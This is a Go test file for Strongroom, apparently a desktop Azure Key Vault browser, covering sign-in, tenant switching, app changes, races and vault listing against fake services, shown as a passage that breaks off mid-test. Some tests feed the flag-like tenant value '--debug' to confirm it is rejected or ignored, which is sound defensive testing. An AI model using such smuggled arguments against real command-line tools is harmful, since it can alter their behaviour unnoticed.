package app

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"math"
	"net/http"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"
	"unicode/utf8"

	"github.com/Azure/azure-sdk-for-go/sdk/azcore"
	"github.com/Azure/azure-sdk-for-go/sdk/azcore/policy"

	"github.com/IstvanCsVarga/strongroom/internal/auth"
	"github.com/IstvanCsVarga/strongroom/internal/azure"
	"github.com/IstvanCsVarga/strongroom/internal/clipboard"
	"github.com/IstvanCsVarga/strongroom/internal/egress"
	"github.com/IstvanCsVarga/strongroom/internal/fakeazure"
	"github.com/IstvanCsVarga/strongroom/internal/search"
	"github.com/IstvanCsVarga/strongroom/internal/store"
	"github.com/IstvanCsVarga/strongroom/internal/terminal"
)

const (
	home  = auth.TenantID(fakeazure.Tenant)
	other = auth.TenantID("22222222-2222-2222-2222-222222222222")
)

// login is a fake way to sign in. It notes what it was asked.
type login struct {
	mu    sync.Mutex
	calls []string
	// asked holds the requests SignIn got.
	asked []policy.TokenRequestOptions
	app   auth.App // of the last sign-in

	cli, resume, signIn, signOut error
	account                      json.RawMessage
	// needs lists the tenants that want the user to sign in to them.
	needs map[string]bool
	user  string // if not the usual one
	fails error  // what whoever asks for a token gets in its place, if anything
	// during runs once while somebody waits for a token.
	during func()
	// signingOut runs while tokens are deleted.
	signingOut func()
}

func (l *login) note(format string, args ...any) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.calls = append(l.calls, fmt.Sprintf(format, args...))
}

func (l *login) GetToken(ctx context.Context, o policy.TokenRequestOptions) (azcore.AccessToken, error) {
	l.mu.Lock()
	need, user, during, fails := l.needs[o.TenantID], l.user, l.during, l.fails
	l.during = nil
	l.mu.Unlock()
	if during != nil {
		during()
	}
	if fails != nil {
		return azcore.AccessToken{}, fails
	}
	if need {
		return azcore.AccessToken{}, &auth.SignInRequiredError{Request: o, Err: errors.New("Azure wants to check that it is still you")}
	}
	return fakeazure.Credential{User: user}.GetToken(ctx, o)
}

func (l *login) FromCLI(ctx context.Context, tenant auth.TenantID) (*auth.Session, error) {
	l.note("cli %s", tenant)
	if l.cli != nil {
		return nil, l.cli
	}
	return auth.Open(ctx, auth.MethodCLI, l, tenant)
}

func (l *login) Resume(ctx context.Context, app auth.App, account json.RawMessage, tenant auth.TenantID) (*auth.Session, error) {
	l.note("resume %s %s", account, tenant)
	l.app = app
	if l.resume != nil {
		return nil, l.resume
	}
	return auth.Open(ctx, auth.MethodBrowser, l, tenant)
}

func (l *login) SignIn(ctx context.Context, app auth.App, request policy.TokenRequestOptions, hint string) (*auth.Session, json.RawMessage, error) {
	l.note("browser %s %s", request.TenantID, hint)
	l.mu.Lock()
	l.asked, l.app = append(l.asked, request), app
	delete(l.needs, request.TenantID)
	l.mu.Unlock()
	if l.signIn != nil {
		return nil, nil, l.signIn
	}
	s, err := auth.Open(ctx, auth.MethodBrowser, l, auth.TenantID(request.TenantID))
	return s, l.account, err
}

func (l *login) SignOut(context.Context) error {
	l.note("sign out")
	if l.signingOut != nil {
		l.signingOut()
	}
	return l.signOut
}

type board struct {
	mu   sync.Mutex
	text string
	mark int64
	busy bool // with another app, so it cannot be cleared
	// broken means that nothing can be copied.
	broken bool
}

func (b *board) Put(s string) (int64, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.broken {
		return 0, errors.New("there is no clipboard")
	}
	b.text = s
	b.mark++
	return b.mark, nil
}

func (b *board) Clear(mark int64) error {
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.busy {
		return errors.New("another app is using the clipboard")
	}
	if mark == b.mark {
		b.text = ""
		b.mark++
	}
	return nil
}

func (b *board) Has(mark int64) bool {
	b.mu.Lock()
	defer b.mu.Unlock()
	return mark == b.mark
}

type fixture struct {
	*Service
	login    *login
	azure    *fakeazure.Azure
	vaults   []*fakeazure.Vault
	board    *board
	settings string
	opened   []string
	quits    int
	themes   []string

	questions []Question
	answer    func(Question) bool // yes if nil
	saves     []string            // the names suggested for files
	folder    string              // where they go
	choose    func(name string) (string, error)
	pick      string // the file that the user opens
	giveUp    func() // as the window does when it closes what it is showing

	terminals  []terminal.Values // what a terminal was to open with. None ever opens
	noTerminal error             // why none can, if so
}

// The tests choose one file after the other, faster than anybody does. So
// they run without the time that Strongroom leaves between two dialogs for a
// file. The test of that time puts it back as it is shipped.
var shipped = between

func init() { between = 0 }

// start makes an app that has saved these settings before.
func start(t *testing.T, saved string) *fixture {
	t.Helper()
	yes := true
	prod := &fakeazure.Vault{Name: "payments-prod", Subscription: "Production", SubscriptionID: "00000000-0000-0000-0000-00000000000a", ResourceGroup: "rg (shared)", Location: "westeurope", RBAC: &yes}
	for i := range 30 {
		prod.Secrets = append(prod.Secrets, &fakeazure.Object{Name: fmt.Sprintf("api-key-%02d", i), Versions: []*fakeazure.Version{
			{ID: strings.Repeat("a", 32), Value: "old", Created: time.Unix(1, 0)},
			{ID: strings.Repeat("b", 32), Value: fmt.Sprintf("value %02d", i), Created: time.Unix(2, 0), ContentType: "text/plain", Tags: map[string]string{"team": fmt.Sprintf("team%02d", i)}},
		}})
	}
	prod.Keys = []*fakeazure.Object{{Name: "signing", Versions: []*fakeazure.Version{{ID: fakeazure.VersionID(), Key: fakeazure.NewKey()}}}}
	prod.Certificates = []*fakeazure.Object{{Name: "web", Versions: []*fakeazure.Version{{ID: fakeazure.VersionID(), CER: fakeazure.NewCertificate("web", time.Unix(1, 0), time.Unix(2, 0))}}}}
	dev := &fakeazure.Vault{Name: "payments-dev", Subscription: "Development", SubscriptionID: "00000000-0000-0000-0000-00000000000b", ResourceGroup: "rg", Location: "westeurope"}

	f := &fixture{login: &login{account: json.RawMessage(`{"homeAccountId":"ada"}`), needs: map[string]bool{}}, vaults: []*fakeazure.Vault{prod, dev}, board: &board{}}
	f.azure = fakeazure.New(f.vaults...)
	f.azure.Tenants = []map[string]string{{"tenantId": string(home), "displayName": "Contoso"}, {"tenantId": string(other), "displayName": "Fabrikam"}}
	f.settings, f.folder = filepath.Join(t.TempDir(), "settings.json"), t.TempDir()
	// A call ends as soon as its session does, and a sign-out or another
	// tenant writes the settings after that, with the app's lock held. A test
	// that has one of them on its way waits for it here, before its folders
	// are removed.
	t.Cleanup(func() {
		if f.Service != nil {
			f.mu.Lock()
			defer f.mu.Unlock()
		}
	})
	if saved != "" {
		if err := os.WriteFile(f.settings, []byte(saved), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	st, err := store.Open(f.settings)
	if err != nil {
		t.Fatal(err)
	}
	f.Service = New(Options{
		Auth: f.login, HTTP: egress.New(f.azure), Store: st, Clipboard: clipboard.New(f.board), Version: "2.0.0",
		OpenURL:   func(u string) error { f.opened = append(f.opened, u); return nil },
		ShowTheme: func() { f.themes = append(f.themes, st.Get().Theme) },
		OpenTerminal: func(v terminal.Values) ([]string, error) {
			f.terminals = append(f.terminals, v)
			if f.noTerminal != nil {
				return nil, f.noTerminal
			}
			return terminal.Names(v)
		},
		Confirm: func(q Question) bool {
			f.questions = append(f.questions, q)
			return f.answer == nil || f.answer(q)
		},
		OpenPath: func(string, ...string) (string, error) { return f.pick, nil },
		SavePath: func(_, name string) (string, error) {
			f.saves = append(f.saves, name)
			if f.choose != nil {
				return f.choose(name)
			}
			return filepath.Join(f.folder, name), nil
		},
	})
	return f
}

// signedIn makes an app with a session from the Azure CLI.
func signedIn(t *testing.T) *fixture {
	t.Helper()
	f := start(t, "")
	if s := f.Start(t.Context()); !s.SignedIn {
		t.Fatalf("not signed in: %+v", s)
	}
	return f
}

func (f *fixture) saved(t *testing.T) string {
	t.Helper()
	b, err := os.ReadFile(f.settings)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func reason(err error) azure.Reason {
	var f failure
	if errors.As(err, &f) {
		return f.Reason
	}
	return azure.Reason(fmt.Sprintf("not for the window: %v", err))
}

func TestStart(t *testing.T) {
	expired := &auth.SignInRequiredError{Request: policy.TokenRequestOptions{TenantID: string(other)}, Err: errors.New("expired")}
	for _, tt := range []struct {
		name, saved string
		cli, resume error
		calls       string
		signedIn    bool
		problem     azure.Reason
	}{
		{"first start", "", nil, nil, "cli ", true, ""},
		{"first start without az", "", auth.ErrNoCLI, nil, "cli ", false, ""},
		{"first start without az login", "", errors.New("run az login"), nil, "cli ", false, ""},
		{"with az before", `{"signIn":"cli","tenantId":"` + string(other) + `"}`, nil, nil, "cli " + string(other), true, ""},
		{"az logged out since", `{"signIn":"cli"}`, errors.New("run az login"), nil, "cli ", false, azure.Other},
		{"az removed since", `{"signIn":"cli"}`, auth.ErrNoCLI, nil, "cli ", false, azure.NoCLI},
		{"with the browser before", `{"signIn":"browser","account":{"a":1},"tenantId":"` + string(other) + `"}`, nil, nil, `resume {"a":1} ` + string(other), true, ""},
		{"browser sign-in expired", `{"signIn":"browser","account":{"a":1}}`, nil, expired, `resume {"a":1} `, false, azure.SignIn},
		{"signed out", `{"signIn":"none"}`, nil, nil, "", false, ""},
		{"odd tenant in the settings", `{"signIn":"cli","tenantId":"--debug"}`, nil, nil, "cli ", true, ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			f := start(t, tt.saved)
			f.login.cli, f.login.resume = tt.cli, tt.resume
			s := f.Start(t.Context())
			if got := strings.Join(f.login.calls, "; "); got != tt.calls {
				t.Errorf("tried %q, want %q", got, tt.calls)
			}
			if s.SignedIn != tt.signedIn || (s.Account == fakeazure.User) != tt.signedIn {
				t.Errorf("got %+v", s)
			}
			if got := s.Problem; (got == nil) != (tt.problem == "") || (got != nil && got.Reason != tt.problem) {
				t.Errorf("problem %+v, want %q", got, tt.problem)
			}
		})
	}
}

func TestSignIn(t *testing.T) {
	f := start(t, `{"signIn":"none"}`)
	f.Start(t.Context())
	s, err := f.SignIn(t.Context(), "")
	if err != nil || !s.SignedIn || s.Method != auth.MethodBrowser || s.Tenant != home {
		t.Fatalf("got %+v, %v", s, err)
	}
	if got := f.saved(t); !strings.Contains(got, `"signIn": "browser"`) || !strings.Contains(got, `"homeAccountId": "ada"`) || !strings.Contains(got, string(home)) {
		t.Errorf("the next start cannot pick this up: %s", got)
	}
	tk, _ := fakeazure.Credential{}.GetToken(t.Context(), policy.TokenRequestOptions{})
	if strings.Contains(f.saved(t), tk.Token) {
		t.Error("a token was saved")
	}
}

// A made-up app could get at what the user allows it, so the window cannot
// choose one by itself.
func TestSetApp(t *testing.T) {
	const id = "abcdef01-2345-6789-abcd-ef0123456789"
	ours := auth.App{ID: id, Tenant: other}
	f := start(t, `{"signIn":"browser","account":{"username":"grace@contoso.com"},"tenantId":"`+string(home)+`"}`)
	f.login.resume = errors.New("no network")
	f.Start(t.Context())

	f.answer = func(Question) bool { return false }
	if ok, err := f.SetApp(t.Context(), id, string(other)); ok || err != nil || f.Settings().AppID != "" {
		t.Errorf("got %v, %v in spite of a no", ok, err)
	}
	if q := f.questions; len(q) != 1 || !strings.Contains(q[0].Text, id) || !strings.Contains(q[0].Text, string(other)) {
		t.Errorf("asked %+v", q)
	}
	for _, wrong := range []string{"", "strongroom", id + " "} {
		if ok, err := f.SetApp(t.Context(), wrong, string(other)); ok || err == nil || len(f.questions) != 1 {
			t.Errorf("%q: got %v, %v", wrong, ok, err)
		}
	}

	f.answer, f.login.calls = nil, nil
	if ok, err := f.SetApp(t.Context(), id, string(other)); !ok || err != nil {
		t.Errorf("got %v, %v", ok, err)
	}
	if v := f.Settings(); v.AppID != id || v.AppTenant != string(other) {
		t.Errorf("got %+v", v)
	}
	// Saving the same once more asks nothing and forgets nobody.
	if ok, err := f.SetApp(t.Context(), id, string(other)); !ok || err != nil || len(f.questions) != 2 {
		t.Errorf("the same again: got %v, %v after %d questions", ok, err, len(f.questions))
	}
	// What is stored belongs to the old app.
	if got := strings.Join(f.login.calls, "; "); got != "sign out" || strings.Contains(f.saved(t), "grace") {
		t.Errorf("did %q and kept %s", got, f.saved(t))
	}
	if _, err := f.SignIn(t.Context(), ""); err != nil || f.login.app != ours {
		t.Errorf("signed in as %+v, %v", f.login.app, err)
	}
	if ok, err := f.SetApp(t.Context(), "", ""); ok || err == nil {
		t.Errorf("got %v, %v while somebody is signed in", ok, err)
	}

	again := start(t, f.saved(t))
	if s := again.Start(t.Context()); !s.SignedIn || again.login.app != ours {
		t.Errorf("got %+v as %+v", s, again.login.app)
	}
	again.SignOut(t.Context())
	// Going back to the usual one harms nobody.
	if ok, err := again.SetApp(t.Context(), "", ""); !ok || err != nil || len(again.questions) > 0 || again.Settings().AppID != "" {
		t.Errorf("got %v, %v after asking %v", ok, err, again.questions)
	}
}

// Somebody who signs in with az is not signed out by choosing an app for later.
func TestSetAppKeepsTheAzureCLI(t *testing.T) {
	f := start(t, `{"signIn":"cli"}`)
	f.login.cli = auth.ErrNoCLI
	f.Start(t.Context())
	if ok, err := f.SetApp(t.Context(), "abcdef01-2345-6789-abcd-ef0123456789", string(other)); !ok || err != nil || !strings.Contains(f.saved(t), `"signIn": "cli"`) {
		t.Errorf("got %v, %v, saved %s", ok, err, f.saved(t))
	}
}

// Signing in can finish while the question is open.
func TestSetAppDuringASignIn(t *testing.T) {
	f := start(t, `{"signIn":"none"}`)
	const id = "abcdef01-2345-6789-abcd-ef0123456789"
	f.answer = func(Question) bool { _, _ = f.SignIn(t.Context(), ""); return true }
	if ok, _ := f.SetApp(t.Context(), id, string(other)); ok || f.Settings().AppID != "" || !f.state(nil).SignedIn {
		t.Errorf("changed the app of somebody who is signed in")
	}

	// The browser is open for the old one, and somebody signs in there after all.
	f.SignOut(t.Context())
	f.answer = nil
	f.login.during = func() {
		if ok, err := f.SetApp(t.Context(), id, string(other)); !ok || err != nil {
			t.Errorf("got %v, %v", ok, err)
		}
	}
	if s, err := f.SignIn(t.Context(), ""); s.SignedIn || err != nil || !strings.Contains(f.saved(t), `"signIn": "none"`) {
		t.Errorf("got %+v, %v, saved %s", s, err, f.saved(t))
	}
}

// Deleting the old tokens can take a while. The window shows the old app if it
// has given up by then, so that has to be true.
func TestSetAppThatWasGivenUp(t *testing.T) {
	f := start(t, `{"signIn":"none"}`)
	ctx, cancel := context.WithCancel(t.Context())
	f.login.signingOut = cancel
	if ok, err := f.SetApp(ctx, "abcdef01-2345-6789-abcd-ef0123456789", string(other)); ok || err == nil || f.Settings().AppID != "" {
		t.Errorf("got %v, %v, set %q", ok, err, f.Settings().AppID)
	}
}

// Nobody can sign in as one app to solve a problem of another.
func TestSetAppForgetsTheOldProblem(t *testing.T) {
	f := start(t, `{"signIn":"browser","account":{"username":"grace@contoso.com"},"tenantId":"`+string(home)+`"}`)
	f.login.resume = &auth.SignInRequiredError{Request: policy.TokenRequestOptions{TenantID: string(home)}, Err: errors.New("expired")}
	old := f.Start(t.Context())
	if ok, err := f.SetApp(t.Context(), "abcdef01-2345-6789-abcd-ef0123456789", string(other)); !ok || err != nil {
		t.Fatal(ok, err)
	}
	if _, err := f.SignIn(t.Context(), old.Problem.SignIn); err == nil || len(f.login.asked) > 0 {
		t.Errorf("got %v after asking for %+v", err, f.login.asked)
	}
	if now := f.Stay(); now.Connection <= old.Connection { // or the window would keep the problem
		t.Errorf("connection %d is not newer than %d", now.Connection, old.Connection)
	}
}

func TestSetAppNeedsTheOldTokensGone(t *testing.T) {
	f := start(t, `{"signIn":"browser","account":{"username":"grace@contoso.com"}}`)
	f.login.resume, f.login.signOut = errors.New("no network"), errors.New("the keychain is locked")
	f.Start(t.Context())
	if ok, err := f.SetApp(t.Context(), "abcdef01-2345-6789-abcd-ef0123456789", string(other)); ok || err == nil || f.Settings().AppID != "" || !strings.Contains(f.saved(t), "grace") {
		t.Errorf("got %v, %v, saved %s", ok, err, f.saved(t))
	}
}

// The app counts as a whole, or not at all.
func TestAnAppInTheSettingsIsChecked(t *testing.T) {
	for _, wrong := range []string{`"appId":"abcdef01-2345-6789-abcd-ef0123456789"`, `"appId":"x","appTenant":"` + string(other) + `"`} {
		f := start(t, `{"signIn":"none",`+wrong+`}`)
		if _, err := f.SignIn(t.Context(), ""); err != nil || f.login.app != (auth.App{}) || f.Settings().AppID != "" {
			t.Errorf("%s: got %v as %+v, shows %q", wrong, err, f.login.app, f.Settings().AppID)
		}
	}
}

// problem returns what the window gets to see of an error, which is its JSON.
func problem(t *testing.T, err error) (p Problem) {
	t.Helper()
	b, _ := json.Marshal(err)
	if json.Unmarshal(b, &p) != nil || p.Reason == "" {
		t.Fatalf("the window cannot use %T: %v", err, err)
	}
	return p
}

// Somebody can run "az login" as another user while the app is open. Then the
// window must not go on showing one name and using another.
func TestAnotherUserInTheAzureCLI(t *testing.T) {
	f := signedIn(t)
	_, _ = f.Vaults(t.Context())
	f.login.user = "bob@contoso.com"
	_, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
	if p := problem(t, err); p.Reason != azure.OtherUser || !strings.Contains(p.Message, "bob@contoso.com") || p.SignIn != "" {
		t.Errorf("got %+v", p)
	}
	s, err := f.UseCLI(t.Context())
	if err != nil || s.Account != "bob@contoso.com" || s.Problem != nil {
		t.Errorf("got %+v, %v", s, err)
	}
	if _, err := f.Items(t.Context(), "payments-prod", azure.Secret, ""); err != nil {
		t.Error(err)
	}
}

// Somebody can do that between the two roles of "Give yourself access" as
// well. The window hears it as what it is, so that it can offer to go on with
// that account, and with it that the first role is there.
func TestAnotherUserBetweenTheRoles(t *testing.T) {
	f := signedIn(t)
	f.azure.Intercept = func(_ http.ResponseWriter, r *http.Request) bool {
		if r.Method == http.MethodPut && strings.Contains(r.URL.Path, "roleAssignments") {
			f.login.mu.Lock()
			f.login.user = "bob@contoso.com"
			f.login.mu.Unlock()
		}
		return false
	}
	_, err := f.GrantAccess(t.Context(), "payments-prod")
	if p := problem(t, err); p.Reason != azure.OtherUser || p.Message != "You have the role Key Vault Secrets User now, but not Key Vault Reader: the Azure CLI is now signed in as bob@contoso.com" {
		t.Errorf("got %+v", p)
	}
	if got := f.vaults[0].Roles; !slices.Equal(got, []string{fakeazure.SecretsUser}) {
		t.Errorf("the user has the roles %v", got)
	}
}

// Azure may ask for a new sign-in in the middle of work, for one vault or for
// another tenant. The browser has to ask for exactly that, and the user has to
// end up where they wanted to be.
func TestSignInSolvesAProblem(t *testing.T) {
	t.Run("in a vault", func(t *testing.T) {
		f := signedIn(t)
		_, _ = f.Vaults(t.Context())
		f.login.needs[string(home)] = true
		_, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
		p := problem(t, err)
		if p.Reason != azure.SignIn || p.SignIn == "" || p.Message != "Azure wants to check that it is still you" {
			t.Fatalf("got %+v", p)
		}
		s, err := f.SignIn(t.Context(), p.SignIn)
		if err != nil || s.Tenant != home {
			t.Fatalf("got %+v, %v", s, err)
		}
		if got := f.login.asked[0]; len(got.Scopes) != 1 || got.Scopes[0] != "https://vault.azure.net/.default" || got.TenantID != string(home) {
			t.Errorf("asked for %+v", got)
		}
		if _, err := f.Items(t.Context(), "payments-prod", azure.Secret, ""); err != nil {
			t.Errorf("after signing in: %v", err)
		}
	})
	t.Run("in another tenant", func(t *testing.T) {
		f := signedIn(t)
		f.login.needs[string(other)] = true
		_, err := f.SwitchTenant(t.Context(), string(other))
		p := problem(t, err)
		if p.Reason != azure.SignIn {
			t.Fatalf("got %+v", p)
		}
		if s, err := f.SignIn(t.Context(), p.SignIn); err != nil || s.Tenant != other {
			t.Errorf("got %+v, %v; want to be in the other tenant", s, err)
		}
	})
	t.Run("in a vault of another tenant", func(t *testing.T) {
		f := signedIn(t)
		f.login.needs[string(other)] = true
		f.azure.Intercept = func(w http.ResponseWriter, r *http.Request) bool {
			if r.Header.Get("Authorization") != "" {
				return false
			}
			w.Header().Set("WWW-Authenticate", `Bearer authorization="https://login.microsoftonline.com/`+string(other)+`", resource="https://vault.azure.net"`)
			w.WriteHeader(http.StatusUnauthorized)
			return true
		}
		_, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
		p := problem(t, err)
		if p.Reason != azure.WrongTenant || p.Tenant != string(other) {
			t.Fatalf("got %+v, want to hear about the other tenant", p)
		}
		if s, err := f.SignIn(t.Context(), p.SignIn); err != nil || s.Tenant != home || f.login.asked[0].TenantID != string(other) {
			t.Errorf("got %+v, %v after asking for %+v; want to stay in the first tenant", s, err, f.login.asked)
		}
	})
	t.Run("and no other", func(t *testing.T) {
		f := signedIn(t)
		_, _ = f.Vaults(t.Context())
		f.login.needs[string(home)], f.login.needs[string(other)] = true, true
		_, err := f.Items(t.Context(), "payments-prod", azure.Secret, "")
		vault := problem(t, err)
		_, _ = f.SwitchTenant(t.Context(), string(other)) // the user tries this, then goes back to the vault
		if s, err := f.SignIn(t.Context(), vault.SignIn); err != nil || s.Tenant != home || f.login.asked[0].TenantID != string(home) {
			t.Errorf("got %+v, %v after asking for %+v", s, err, f.login.asked)
		}
		// The vault's problem is solved. A button that is still there for it must
		// not take the user to another tenant.
		f.login.asked = nil
		for _, old := range []string{vault.SignIn, "made up"} {
			if s, err := f.SignIn(t.Context(), old); err == nil || f.login.asked != nil {
				t.Errorf("%q: got %+v after asking for %+v", old, s, f.login.asked)
			}
		}
		// Whoever signs in without a problem wants to start afresh.
		if _, err := f.SignIn(t.Context(), ""); err != nil || f.login.asked[0].TenantID != "" || len(f.login.asked[0].Scopes) != 0 {
			t.Errorf("%v after asking for %+v", err, f.login.asked)
		}
	})
}

// Getting a session can take a while. What counts is what the user wanted last,
// not what Azure answers last.
func TestTheLastWishCounts(t *testing.T) {
	get := map[string]func(f *fixture, ctx context.Context) (State, error){
		"Start":        func(f *fixture, ctx context.Context) (State, error) { return f.Start(ctx), nil },
		"SignIn":       func(f *fixture, ctx context.Context) (State, error) { return f.SignIn(ctx, "") },
		"UseCLI":       func(f *fixture, ctx context.Context) (State, error) { return f.UseCLI(ctx) },
		"SwitchTenant": func(f *fixture, ctx context.Context) (State, error) { return f.SwitchTenant(ctx, string(other)) },
	}
	for name, get := range get {
		t.Run("signing out during "+name, func(t *testing.T) {
			f := signedIn(t)
			var out State
			f.login.during = func() { out = f.SignOut(t.Context()) }
			s, err := get(f, t.Context())
			if err != nil || s.SignedIn || s.Connection != out.Connection {
				t.Errorf("got %+v, %v; want what signing out said: %+v", s, err, out)
			}
			if _, err := f.Vaults(t.Context()); reason(err) != azure.SignIn {
				t.Errorf("signed in again: %v", err)
			}
			if got := f.saved(t); !strings.Contains(got, `"signIn": "none"`) || strings.Contains(got, string(home)) || strings.Contains(got, string(other)) {
				t.Errorf("the next start would sign in again: %s", got)
			}
		})
		// Signing out also makes what is under way fail. Nobody wants to know.
		t.Run("a failure of "+name+" after signing out", func(t *testing.T) {
			if name == "Start" {
				t.Skip("never fails")
			}
			f := signedIn(t)
			f.login.needs[""], f.login.needs[string(home)], f.login.needs[string(other)] = true, true, true
			f.login.during = func() { f.SignOut(t.Context()) }
			if s, err := get(f, t.Context()); err != nil || s.SignedIn || s.Problem != nil {
				t.Errorf("got %+v, %v", s, err)
			}
		})
	}
	// The browser went to another tenant, for one of its vaults.
	t.Run("signing out on the way back to the first tenant", func(t *testing.T) {
		f := signedIn(t)
		f.asked["shared"] = signIn{policy.TokenRequestOptions{TenantID: string(other)}, home}
		f.login.needs[string(home)] = true
		f.login.during = func() { f.SignOut(t.Context()) }
		if s, err := f.SignIn(t.Context(), "shared"); err != nil || s.SignedIn || s.Problem != nil {
			t.Errorf("got %+v, %v", s, err)
		}
	})
	// az takes its time, so the user tries the browser.
	t.Run("the browser during UseCLI", func(t *testing.T) {
		f := start(t, `{"signIn":"none"}`)
		f.Start(t.Context())
		f.login.during = func() {
			if _, err := f.SignIn(t.Context(), ""); err != nil {
				t.Error(err)
			}
		}
		if s, err := f.UseCLI(t.Context()); err != nil || s.Method != auth.MethodBrowser {
			t.Errorf("got %+v, %v", s, err)
		}
		if slices.Contains(f.login.calls, "sign out") {
			t.Error("deleted the tokens that the browser had just brought")
		}
	})
}

// The window can give up on a change, but that may come too late to stop it.
// What Stay returns has to be true from then on.
func TestStay(t *testing.T) {
	for name, get := range map[string]func(f *fixture) (State, error){
		"SignIn":       func(f *fixture) (State, error) { return f.SignIn(t.Context(), "") },
		"UseCLI":       func(f *fixture) (State, error) { return f.UseCLI(t.Context()) },
		"SwitchTenant": func(f *fixture) (State, error) { return f.SwitchTenant(t.Context(), string(other)) },
	} {
		f := signedIn(t)
		before := f.state(nil)
		var stayed State
		f.login.during = func() { stayed = f.Stay() }
		s, err := get(f)
		if err != nil || stayed != before || s != before || f.state(nil) != before {
			t.Errorf("%s went on: %+v, %v; %+v after staying with %+v", name, s, err, f.state(nil), before)
		}
		if s, err = get(f); err != nil || s == before || f.Stay() != s {
			t.Errorf("%s, too late to stop: %+v, %v; told the window %+v", name, s, err, f.Stay())
		}
	}
}

// The window keeps the state with the highest number, because answers can
// arrive in any order.
func TestEveryChangeHasItsNumber(t *testing.T) {
	f := signedIn(t)
	last := f.state(nil).Connection
	for _, change := range []func() (State, error){
		func() (State, error) { return f.SwitchTenant(t.Context(), string(other)) },
		func() (State, error) { return f.SwitchTenant(t.Context(), string(other)) }, // starts over, too
		func() (State, error) { return f.UseCLI(t.Context()) },
		func() (State, error) { return f.SignOut(t.Context()), nil },
		func() (State, error) { return f.SignIn(t.Context(), "") },
	} {
		s, err := change()
		if err != nil || s.Connection <= last {
			t.Errorf("number %d after %d: %+v, %v", s.Connection, last, s, err)
		}
		last = s.Connection
	}
	f.login.signIn = errors.New("no")
	_, _ = f.SignIn(t.Context(), "")
	if now := f.state(nil).Connection; now != last {
		t.Errorf("a sign-in that failed changed the number from %d to %d", last, now)
	}
}

func TestAFailedSignInChangesNothing(t *testing.T) {
	f := signedIn(t)
	f.login.signIn = errors.New("you are not a member of this tenant")
	if _, err := f.SignIn(t.Context(), ""); problem(t, err).Message != "you are not a member of this tenant" {
		t.Errorf("got %v", err)
	}
	if _, err := f.Vaults(t.Context()); err != nil {
		t.Errorf("lost the session: %v", err)
	}
}

// The window forgets about a sign-in that the user cancels. If it went through
// all the same, the window would show one account and use another.
func TestACancelledSignInChangesNothing(t *testing.T) {
	f := signedIn(t)
	ctx, cancel := context.WithCancel(t.Context())
	f.login.during = cancel
	if s, err := f.SignIn(ctx, ""); err == nil {
		t.Errorf("signed in: %+v", s)
	}
	if s := f.state(nil); s.Method != auth.MethodCLI {
		t.Errorf("now signed in with %q", s.Method)
	}
}

func TestUseCLI(t *testing.T) {
	f := start(t, `{"signIn":"browser","account":{"a":1},"tenantId":"`+string(other)+`"}`)
	f.login.resume = errors.New("expired")
	f.Start(t.Context())
	s, err := f.UseCLI(t.Context())
	if err != nil || !s.SignedIn || s.Method != auth.MethodCLI || s.Tenant != home {
		t.Fatalf("got %+v, %v", s, err)
	}
	if got := strings.Join(f.login.calls[1:], "; "); got != "cli ; sign out" {
		t.Errorf("got %q; want the CLI's own tenant, and the browser's tokens deleted", got)
	}
	if strings.Contains(f.saved(t), `"a"`) {
		t.Error("the browser account is still saved")
	}

	f = start(t, `{"signIn":"none"}`)
	f.login.cli = auth.ErrNoCLI
	if _, err := f.UseCLI(t.Context()); reason(err) != azure.NoCLI {
		t.Errorf("got %v", err)
	}
}

func TestSignOut(t *testing.T) {
	f := start(t, `{"signIn":"browser","account":{"a":1},"tenantId":"`+string(other)+`","pins":["keep"],"theme":"dark"}`)
	f.Start(t.Context())
	if s := f.SignOut(t.Context()); s.SignedIn || s.Account != "" || s.Problem != nil {
		t.Errorf("got %+v", s)
	}
	if !slices.Contains(f.login.calls, "sign out") {
		t.Error("the tokens were not deleted")
	}
	if got := f.saved(t); strings.Contains(got, `"a"`) || strings.Contains(got, string(other)) || !strings.Contains(got, "keep") || !strings.Contains(got, "dark") {
		t.Errorf("saved %s", got)
	}
	if _, err := f.Vaults(t.Context()); reason(err) != azure.SignIn {
		t.Errorf("still has access: %v", err)
	}
	again := start(t, f.saved(t))
	if s := again.Start(t.Context()); s.SignedIn || len(again.login.calls) != 0 {
		t.Errorf("signed in again by itself: %+v, %v", s, again.login.calls)
	}

	f = signedIn(t)
	f.login.signOut = errors.New("the keychain is locked")
	if s := f.SignOut(t.Context()); s.SignedIn || s.Problem == nil || !strings.Contains(s.Problem.Message, "locked") {
		t.Errorf("tokens may be left behind, but the user was told %+v", s)
	}
}

func TestTenants(t *testing.T) {
	f := signedIn(t)
	tenants, err := f.Tenants(t.Context())
	if err != nil || len(tenants) != 2 || tenants[0].Name != "Contoso" || tenants[1].ID != other {
		t.Fatalf("got %+v, %v", tenants, err)
	}
	if s, err := f.SwitchTenant(t.Context(), string(other)); err != nil || s.Tenant != other {
		t.Fatalf("got %+v, %v", s, err)
	}
	again := start(t, f.saved(t))
	if s := again.Start(t.Context()); s.Tenant != other {
		t.Errorf("the next start opened %+v", s)
	}
	for _, bad := range []string{"", "contoso.com", "--debug"} {
		if _, err := f.SwitchTenant(t.Context(), bad); err == nil {
			t.Errorf("accepted tenant %q", bad)
		}
	}
}

func items(t *testing.T, f *fixture, vault string, kind azure.Kind) []azure.Item {
	t.Helper()
	var all []azure.Item
	for next := ""; ; {
		page, err := f.Items(t.Context(), vault, kind, next)
		if err != nil {
			t.Fatal(err)
		}
		all = append(all, page.Items...)
		if next = page.Next; next == "" {
			return all
		}
	}
}

func TestVaultsAndItems(t *testing.T) {
	f := signedIn(t)
	vaults, err := f.Vaults(t.Context())
	if err != nil || len(vaults) != 2 || vaults[0].Name != "payments-dev" {
		t.Fatalf("got %+v, %v", vaults, err)
	}
	if got := items(t, f, "payments-prod", azure.Secret); len(got) != 30 {
		t.Errorf("got %d secrets", len(got))
	}
	if got, err := f.Items(t.Context(), "payments-dev", azure.Secret, ""); err != nil || got.Items == nil || len(got.Items) != 0 || got.Next != "" {
